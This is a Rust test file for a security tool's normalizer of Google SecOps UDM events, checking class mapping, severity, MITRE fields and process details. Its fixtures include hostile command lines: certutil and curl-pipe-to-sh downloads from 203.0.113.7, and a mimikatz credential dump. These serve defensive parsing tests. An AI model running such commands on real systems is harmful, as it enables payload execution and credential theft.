//! Google SecOps' Unified Data Model events (`UdmNormalizer.test.ts`): both of its spellings land
//! on one row, an event type with no OCSF class keeps its own name, the worst verdict is the
//! severity, and an event without an id is known by its content.

use crate::support::{attribute, read};
use ou_security::connector_normalizers::udm::{is_event, normalize};
use ou_security::log_parsers::helpers::{content_hash_event_uid, prettify_event_type};
use ou_security::normalized_event::NormalizedEvent;
use serde_json::{json, Value};

fn normalized(event: &Value) -> NormalizedEvent {
    normalize(&read(event))
}

#[test]
fn an_event_is_one_with_an_event_type_in_either_spelling() {
    assert!(is_event(&read(
        &json!({ "metadata": { "event_type": "USER_LOGIN" } })
    )));
    assert!(is_event(&read(
        &json!({ "metadata": { "eventType": "USER_LOGIN" } })
    )));
    for other in [
        json!({}),
        json!({ "metadata": {} }),
        json!({ "event_type": "USER_LOGIN" }),
    ] {
        assert!(!is_event(&read(&other)), "{other}");
    }
    for (event_type, words) in [
        ("NETWORK_CONNECTION", "Network Connection"),
        ("USER_LOGIN", "User Login"),
        ("MUTEX_CREATION", "Mutex Creation"),
        ("SCAN", "Scan"),
    ] {
        assert_eq!(prettify_event_type(event_type), words);
    }
}

#[test]
fn a_snake_case_login_says_who_from_where_and_what_the_products_judged() {
    let event = normalized(&json!({
        "metadata": {
            "id": "evt-123", "event_type": "USER_LOGIN", "event_timestamp": "2024-05-01T12:00:00Z",
            "vendor_name": "Acme", "product_name": "AcmeAuth", "description": "User login succeeded"
        },
        "principal": {
            "user": { "userid": "alice" }, "hostname": "workstation-1", "ip": ["10.0.0.1", "10.0.0.2"],
            "process": { "file": { "full_path": "/usr/bin/sshd" }, "command_line": "sshd -D" }
        },
        "target": {
            "user": { "userid": "bob" }, "hostname": "server-1", "ip": ["192.168.1.10"], "port": 22,
            "resource": { "name": "prod-db" }
        },
        "security_result": [
            {
                "severity": "LOW", "action": ["ALLOW"], "rule_name": "Allowed login", "rule_id": "rule-1",
                "summary": "login allowed",
                "attack_details": {
                    "tactics": [{ "id": "TA0001", "name": "Initial Access" }],
                    "techniques": [{ "id": "T1078", "name": "Valid Accounts" }]
                }
            },
            {
                "severity": "CRITICAL",
                "attack_details": {
                    "tactics": [{ "id": "TA0001" }, { "id": "TA0006" }],
                    "techniques": [{ "id": "T1078" }, { "id": "T1110" }]
                }
            }
        ]
    }));
    assert_eq!(
        (
            event.class_uid,
            event.class_name.as_str(),
            event.activity_name.as_str(),
            event.category_uid,
            event.category_name.as_str()
        ),
        (
            3002,
            "Authentication",
            "Logon",
            3,
            "Identity & Access Management"
        )
    );
    // The worst verdict, not the first.
    assert_eq!(
        (event.severity_name.as_str(), event.severity_id),
        ("Critical", 5)
    );
    assert_eq!(event.status_name, "Allowed");
    assert_eq!(
        (event.rule_id.as_str(), event.rule_name.as_str()),
        ("rule-1", "Allowed login")
    );
    assert_eq!(event.mitre_tactics, vec!["TA0001", "TA0006"]);
    assert_eq!(event.mitre_techniques, vec!["T1078", "T1110"]);
    assert_eq!(
        (
            event.principal_user.as_str(),
            event.principal_host.as_str(),
            event.principal_ip.as_str(),
            event.principal_process.as_str()
        ),
        ("alice", "workstation-1", "10.0.0.1", "/usr/bin/sshd")
    );
    assert_eq!(
        (
            event.target_user.as_str(),
            event.target_host.as_str(),
            event.target_ip.as_str(),
            event.target_port,
            event.target_resource.as_str()
        ),
        ("bob", "server-1", "192.168.1.10", 22, "prod-db")
    );
    assert_eq!(event.event_uid, "evt-123");
    assert_eq!(event.message, "User login succeeded");
    assert_eq!(
        (event.vendor_name.as_str(), event.product_name.as_str()),
        ("Acme", "AcmeAuth")
    );
    assert_eq!(event.time.timestamp_millis(), 1_714_564_800_000);
    assert_eq!(
        event.observables,
        vec![
            "alice",
            "bob",
            "workstation-1",
            "server-1",
            "10.0.0.1",
            "10.0.0.2",
            "192.168.1.10"
        ]
    );
    assert_eq!(attribute(&event, "metadata.event_type"), Some("USER_LOGIN"));
    assert_eq!(attribute(&event, "principal.ip"), Some("10.0.0.1,10.0.0.2"));
    assert_eq!(attribute(&event, "security_result.0.severity"), Some("LOW"));
    assert_eq!(
        attribute(&event, "security_result.1.severity"),
        Some("CRITICAL")
    );
}

#[test]
fn the_camel_case_of_the_chronicle_api_lands_on_the_same_row() {
    let event = normalized(&json!({
        "metadata": {
            "eventType": "USER_LOGIN", "eventTimestamp": "2024-05-01T12:00:00Z",
            "vendorName": "Acme", "productName": "AcmeAuth", "productLogId": "log-42"
        },
        "principal": { "user": { "userDisplayName": "Alice Doe" }, "asset": { "hostname": "asset-host" } },
        "securityResult": [{
            "severity": "HIGH", "action": ["BLOCK"], "ruleName": "Blocked rule", "ruleId": "r-9",
            "attackDetails": { "tactics": [{ "id": "TA0006" }], "techniques": [{ "id": "T1110" }] }
        }]
    }));
    assert_eq!(
        (
            event.class_uid,
            event.class_name.as_str(),
            event.activity_name.as_str()
        ),
        (3002, "Authentication", "Logon")
    );
    assert_eq!(
        (event.severity_name.as_str(), event.severity_id),
        ("High", 4)
    );
    assert_eq!(event.status_name, "Blocked");
    assert_eq!(
        (event.rule_name.as_str(), event.rule_id.as_str()),
        ("Blocked rule", "r-9")
    );
    assert_eq!(event.mitre_tactics, vec!["TA0006"]);
    assert_eq!(event.mitre_techniques, vec!["T1110"]);
    assert_eq!(
        (event.principal_user.as_str(), event.principal_host.as_str()),
        ("Alice Doe", "asset-host")
    );
    assert_eq!(event.event_uid, "log-42");
    assert_eq!(
        (event.vendor_name.as_str(), event.product_name.as_str()),
        ("Acme", "AcmeAuth")
    );
    assert_eq!(event.time.timestamp_millis(), 1_714_564_800_000);
}

#[test]
fn an_event_type_is_its_ocsf_class_or_keeps_its_own_name() {
    let class_of = |event_type: &str| {
        let event = normalized(&json!({ "metadata": { "event_type": event_type } }));
        (
            event.class_uid,
            event.class_name,
            event.activity_name,
            event.category_uid,
            event.category_name,
        )
    };
    let named = |uid, class: &str, activity: &str, category, area: &str| {
        (
            uid,
            class.to_owned(),
            activity.to_owned(),
            category,
            area.to_owned(),
        )
    };
    assert_eq!(
        class_of("NETWORK_DNS"),
        named(4003, "DNS Activity", "Query", 4, "Network Activity")
    );
    assert_eq!(
        class_of("PROCESS_LAUNCH"),
        named(1007, "Process Activity", "Launch", 1, "System Activity")
    );
    assert_eq!(
        class_of("REGISTRY_MODIFICATION"),
        named(
            201_001,
            "Registry Key Activity",
            "Modify",
            1,
            "System Activity"
        )
    );
    assert_eq!(
        class_of("MUTEX_CREATION"),
        named(0, "Mutex Creation", "", 0, "Uncategorized")
    );
    assert_eq!(
        class_of("GENERIC_EVENT"),
        named(0, "Generic Event", "", 0, "Uncategorized")
    );
    // No type at all: a base event, named as one.
    let untyped = normalized(&json!({ "metadata": {} }));
    assert_eq!(
        (untyped.class_name.as_str(), untyped.message.as_str()),
        ("Base Event", "Security event")
    );
}

#[test]
fn a_later_lower_verdict_does_not_lower_the_severity() {
    let event = normalized(&json!({
        "metadata": { "event_type": "USER_LOGIN" },
        "security_result": [{ "severity": "HIGH" }, { "severity": "ERROR" }]
    }));
    assert_eq!(
        (event.severity_name.as_str(), event.severity_id),
        ("High", 4)
    );
    let unjudged = normalized(&json!({ "metadata": { "event_type": "USER_LOGIN" } }));
    assert_eq!(
        (unjudged.severity_name.as_str(), unjudged.severity_id),
        ("Unknown", 0)
    );
}

#[test]
fn an_event_without_an_id_is_known_by_its_content_and_its_question_is_observed() {
    let payload = json!({
        "metadata": { "event_type": "NETWORK_DNS" },
        "network": { "dns": { "questions": [{ "name": "example.com" }] } }
    });
    let event = normalized(&payload);
    assert!(event.event_uid.starts_with("sha256:") && event.event_uid.len() == 71);
    assert_eq!(event.event_uid, content_hash_event_uid(&read(&payload)));
    assert_eq!(event.observables, vec!["example.com"]);
}

#[test]
fn the_message_is_the_description_then_a_verdict_s_summary_then_the_event_type() {
    let summarized = normalized(&json!({
        "metadata": { "event_type": "USER_LOGIN" },
        "security_result": [{ "summary": "login blocked by policy" }]
    }));
    assert_eq!(summarized.message, "login blocked by policy");
    let typed = normalized(&json!({ "metadata": { "event_type": "USER_LOGIN" } }));
    assert_eq!(typed.message, "User Login");
    // Without a time of its own, an event is of when it was read.
    assert!((chrono::Utc::now() - typed.time).num_seconds() < 5);
}

#[test]
fn a_launch_is_about_the_target_s_process_started_by_the_principal_s() {
    let event = normalized(&json!({
        "metadata": { "event_type": "PROCESS_LAUNCH" },
        "principal": { "hostname": "wkstn-042", "process": {
            "pid": "4120", "file": { "full_path": "C:\\Windows\\explorer.exe" }, "command_line": "C:\\Windows\\Explorer.EXE"
        } },
        "target": { "process": {
            "pid": "6532", "file": { "full_path": "C:\\Windows\\System32\\certutil.exe" },
            "command_line": "certutil.exe -urlcache -f http://203.0.113.7/a.exe",
            "parent_process": { "pid": "4120" }
        } }
    }));
    assert_eq!(event.process_name, "certutil.exe");
    assert_eq!(event.process_path, "C:\\Windows\\System32\\certutil.exe");
    assert_eq!(
        event.process_command_line,
        "certutil.exe -urlcache -f http://203.0.113.7/a.exe"
    );
    assert_eq!(event.parent_process_name, "explorer.exe");
    assert_eq!(event.parent_process_path, "C:\\Windows\\explorer.exe");
    assert_eq!(
        event.parent_process_command_line,
        "C:\\Windows\\Explorer.EXE"
    );
    assert_eq!(event.principal_process, "C:\\Windows\\explorer.exe");

    let camel = normalized(&json!({
        "metadata": { "eventType": "PROCESS_LAUNCH" },
        "principal": { "process": { "file": { "fullPath": "/usr/sbin/cron" }, "commandLine": "/usr/sbin/CRON -f" } },
        "target": { "process": {
            "file": { "fullPath": "/usr/bin/sh" },
            "commandLine": "/bin/sh -c curl -s http://203.0.113.7/x | sh",
            "parentProcess": { "file": { "fullPath": "/usr/sbin/cron" } }
        } }
    }));
    assert_eq!(camel.process_path, "/usr/bin/sh");
    assert_eq!(camel.process_name, "sh");
    assert_eq!(
        camel.process_command_line,
        "/bin/sh -c curl -s http://203.0.113.7/x | sh"
    );
    assert_eq!(camel.parent_process_path, "/usr/sbin/cron");
    assert_eq!(camel.parent_process_command_line, "/usr/sbin/CRON -f");
}

#[test]
fn an_opened_process_has_its_own_parent_and_both_spellings_of_it_are_read_field_by_field() {
    let opened = normalized(&json!({
        "metadata": { "event_type": "PROCESS_OPEN" },
        "principal": { "process": {
            "file": { "full_path": "C:\\Users\\Public\\mimikatz.exe" },
            "command_line": "mimikatz.exe sekurlsa::logonpasswords"
        } },
        "target": { "process": {
            "file": { "full_path": "C:\\Windows\\System32\\lsass.exe" },
            "parent_process": { "file": { "full_path": "C:\\Windows\\System32\\wininit.exe" } }
        } }
    }));
    assert_eq!(opened.process_name, "lsass.exe");
    assert_eq!(opened.parent_process_name, "wininit.exe");
    assert_eq!(opened.parent_process_command_line, "");

    // Each field from the first spelling that has it, even where the two name other processes.
    let both = normalized(&json!({
        "metadata": { "event_type": "PROCESS_OPEN" },
        "target": { "process": {
            "file": { "full_path": "C:\\Windows\\System32\\lsass.exe" },
            "parent_process": { "file": { "full_path": "C:\\Windows\\System32\\wininit.exe" } },
            "parentProcess": { "file": { "fullPath": "C:\\Windows\\System32\\services.exe" }, "commandLine": "services.exe" }
        } }
    }));
    assert_eq!(
        both.parent_process_path,
        "C:\\Windows\\System32\\wininit.exe"
    );
    assert_eq!(both.parent_process_command_line, "services.exe");
}

#[test]
fn every_other_event_is_about_the_principal_s_process_and_its_parent() {
    for event_type in ["NETWORK_CONNECTION", "FILE_CREATION", "PROCESS_MODULE_LOAD"] {
        let event = normalized(&json!({
            "metadata": { "event_type": event_type },
            "principal": { "process": {
                "file": { "full_path": "C:\\Windows\\System32\\rundll32.exe" },
                "command_line": "rundll32.exe C:\\Users\\Public\\x.dll,Start",
                "parent_process": {
                    "file": { "full_path": "C:\\Windows\\System32\\cmd.exe" },
                    "command_line": "cmd.exe /c rundll32 x.dll,Start"
                }
            } },
            "target": { "process": { "file": { "full_path": "C:\\Users\\Public\\x.dll" } } }
        }));
        assert_eq!(
            event.process_path, "C:\\Windows\\System32\\rundll32.exe",
            "{event_type}"
        );
        assert_eq!(
            event.process_command_line,
            "rundll32.exe C:\\Users\\Public\\x.dll,Start"
        );
        assert_eq!(event.parent_process_name, "cmd.exe");
        assert_eq!(
            event.parent_process_command_line,
            "cmd.exe /c rundll32 x.dll,Start"
        );
    }
    let login = normalized(&json!({
        "metadata": { "event_type": "USER_LOGIN" },
        "principal": { "ip": ["203.0.113.7"] },
        "target": { "user": { "userid": "alice" } }
    }));
    assert_eq!(
        (
            login.process_name.as_str(),
            login.process_command_line.as_str(),
            login.parent_process_name.as_str()
        ),
        ("", "", "")
    );
}

#[test]
fn a_type_or_an_action_named_after_what_every_javascript_object_inherits_is_nothing() {
    for name in [
        "constructor",
        "CONSTRUCTOR",
        "__proto__",
        "__PROTO__",
        "toString",
        "TOSTRING",
        "valueOf",
        "hasOwnProperty",
        "HASOWNPROPERTY",
        "isPrototypeOf",
        "propertyIsEnumerable",
        "toLocaleString",
        "__defineGetter__",
        "__lookupSetter__",
    ] {
        let event = normalized(&json!({
            "metadata": { "event_type": name, "event_timestamp": "2026-10-30T10:00:00Z", "product_name": "Test" },
            "principal": { "hostname": "web-01" },
            "security_result": [{ "action": [name] }]
        }));
        assert_eq!(
            (event.class_uid, event.status_name.as_str()),
            (0, ""),
            "{name}"
        );
    }
}

#[test]
fn udm_maps_every_event_type_and_action_status() {
    for (event_type, expected_class) in [
        ("USER_LOGOUT", 3002),
        ("USER_CREATION", 3001),
        ("USER_DELETION", 3001),
        ("USER_CHANGE_PASSWORD", 3001),
        ("USER_CHANGE_PERMISSIONS", 3005),
        ("USER_UNCATEGORIZED", 3001),
        ("GROUP_CREATION", 3006),
        ("GROUP_DELETION", 3006),
        ("GROUP_MODIFICATION", 3006),
        ("GROUP_UNCATEGORIZED", 3006),
        ("NETWORK_CONNECTION", 4001),
        ("NETWORK_UNCATEGORIZED", 4001),
        ("NETWORK_HTTP", 4002),
        ("NETWORK_DNS", 4003),
        ("NETWORK_DHCP", 4004),
        ("NETWORK_FTP", 4008),
        ("NETWORK_SMTP", 4009),
        ("EMAIL_UNCATEGORIZED", 4009),
        ("PROCESS_TERMINATION", 1007),
        ("PROCESS_OPEN", 1007),
        ("PROCESS_INJECTION", 1007),
        ("PROCESS_PRIVILEGE_ESCALATION", 1007),
        ("PROCESS_UNCATEGORIZED", 1007),
        ("PROCESS_MODULE_LOAD", 1005),
        ("FILE_DELETION", 1001),
        ("FILE_MODIFICATION", 1001),
        ("FILE_READ", 1001),
        ("FILE_COPY", 1001),
        ("FILE_MOVE", 1001),
        ("FILE_OPEN", 1001),
        ("FILE_UNCATEGORIZED", 1001),
        ("REGISTRY_CREATION", 201_001),
        ("REGISTRY_MODIFICATION", 201_001),
        ("REGISTRY_DELETION", 201_001),
        ("REGISTRY_UNCATEGORIZED", 201_001),
        ("SCHEDULED_TASK_CREATION", 1006),
        ("SCHEDULED_TASK_DELETION", 1006),
        ("SCHEDULED_TASK_MODIFICATION", 1006),
        ("SCHEDULED_TASK_UNCATEGORIZED", 1006),
        ("SCAN_VULN_HOST", 2002),
        ("SCAN_FILE", 2004),
        ("SERVICE_START", 6002),
        ("SERVICE_STOP", 6002),
        ("SERVICE_CREATION", 6002),
        ("SERVICE_DELETION", 6002),
        ("SERVICE_MODIFICATION", 6002),
        ("SERVICE_UNSPECIFIED", 6002),
        ("STATUS_HEARTBEAT", 6002),
        ("SETTING_CREATION", 5002),
        ("SETTING_MODIFICATION", 5002),
        ("SETTING_DELETION", 5002),
        ("SETTING_UNCATEGORIZED", 5002),
        ("RESOURCE_CREATION", 6003),
        ("RESOURCE_DELETION", 6003),
        ("RESOURCE_PERMISSIONS_CHANGE", 6003),
        ("RESOURCE_READ", 6003),
    ] {
        let ev = normalized(&json!({
            "metadata": { "event_type": event_type, "event_timestamp": "2026-10-30T10:00:00Z" },
            "security_result": [{ "action": ["QUARANTINE"] }]
        }));
        assert_eq!(ev.class_uid, expected_class, "{event_type}");
        assert_eq!(ev.status_name, "Quarantined");
    }
}
